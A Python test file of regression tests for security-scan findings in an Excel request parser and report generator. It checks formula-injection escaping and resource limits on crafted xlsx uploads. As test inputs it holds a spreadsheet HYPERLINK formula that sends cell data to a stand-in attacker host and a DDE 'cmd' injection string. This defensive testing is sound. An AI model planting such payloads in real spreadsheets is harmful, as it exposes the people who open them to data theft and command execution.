"""Regression tests for the findings of the 2026-12-03 security scan."""
from __future__ import annotations

import io
import re
import time
import zipfile

import openpyxl
import pytest

from app.services.request_check import excel_parser
from app.services.request_check.excel_parser import (
    ExcelRequestTooLarge,
    parse_excel_request,
)
from app.services.request_check.excel_report import generate_excel_report
from app.services.request_check.schemas import CheckedLine
from app.utils.excel_safe import set_text

PAYLOAD = '=HYPERLINK("http://attacker.example/?"&F2,"OPEN")'


def _xlsx(rows) -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    for row in rows:
        ws.append(row)
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _patch_sheet_xml(data: bytes, transform) -> bytes:
    src = zipfile.ZipFile(io.BytesIO(data))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as dst:
        for item in src.infolist():
            content = src.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                content = transform(content)
            dst.writestr(item, content)
    return out.getvalue()


# --- F2 / F7: formulas from untrusted text -------------------------------


def test_set_text_keeps_formula_like_strings_as_text():
    wb = openpyxl.Workbook()
    cell = set_text(wb.active["A1"], PAYLOAD)
    assert cell.data_type == "s"
    assert cell.value == PAYLOAD


def test_set_text_leaves_numbers_alone():
    wb = openpyxl.Workbook()
    cell = set_text(wb.active["A1"], 42)
    assert cell.data_type == "n"


def test_request_report_does_not_turn_input_into_formulas():
    rows = [
        CheckedLine(
            input_sku=PAYLOAD,
            requested_qty=1,
            found=True,
            sku="=1+1",
            name="=cmd|' /C calc'!A0",
            brand="=BRAND()",
            stock_qty=3,
            status="Хватает",
        )
    ]
    report = generate_excel_report(rows)
    ws = openpyxl.load_workbook(report).worksheets[0]
    for col in range(1, 5):
        cell = ws.cell(row=2, column=col)
        assert cell.data_type == "s", (col, cell.value)
    assert ws.cell(row=2, column=1).value == PAYLOAD


# --- F1: crafted request .xlsx -------------------------------------------


def test_normal_request_file_still_parses():
    data = _xlsx([["SKU", "Qty"], ["ab-1", 2], ["CD-2", None]])
    lines = parse_excel_request(data)
    assert [(line.sku, line.requested_qty) for line in lines] == [
        ("AB-1", 2),
        ("CD-2", 1),
    ]


def test_declared_huge_dimension_does_not_pad_rows():
    data = _xlsx([["SKU", "Qty"]] + [[f"S{i}", 1] for i in range(200)])
    data = _patch_sheet_xml(
        data,
        lambda xml: re.sub(rb'<dimension ref="[^"]*"', b'<dimension ref="A1:XFD1048576"', xml),
    )
    assert b"XFD1048576" in zipfile.ZipFile(io.BytesIO(data)).read("xl/worksheets/sheet1.xml")

    started = time.monotonic()
    lines = parse_excel_request(data)
    assert len(lines) == 200
    assert time.monotonic() - started < 5


def test_too_many_rows_is_rejected(monkeypatch):
    monkeypatch.setattr(excel_parser, "MAX_ROWS", 10)
    data = _xlsx([["SKU"]] + [[f"S{i}"] for i in range(20)])
    with pytest.raises(ExcelRequestTooLarge):
        parse_excel_request(data)


def test_huge_uncompressed_sheet_is_rejected_before_parsing(monkeypatch):
    monkeypatch.setattr(excel_parser, "MAX_UNCOMPRESSED_XML_BYTES", 1024)
    data = _xlsx([["SKU"]] + [[f"S{i}"] for i in range(500)])
    with pytest.raises(ExcelRequestTooLarge):
        parse_excel_request(data)


def test_not_a_zip_is_a_clean_error():
    with pytest.raises(ValueError):
        parse_excel_request(b"not an xlsx")


# --- F5: search callbacks registered once --------------------------------


def test_search_callbacks_are_registered_once(monkeypatch):
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "123456:TEST")
    from app.bot.handlers import search

    callbacks = [h.callback.__name__ for h in search.router.callback_query.handlers]
    for name in ("exit_search", "stay_in_search", "back_to_main_menu"):
        assert callbacks.count(name) == 1
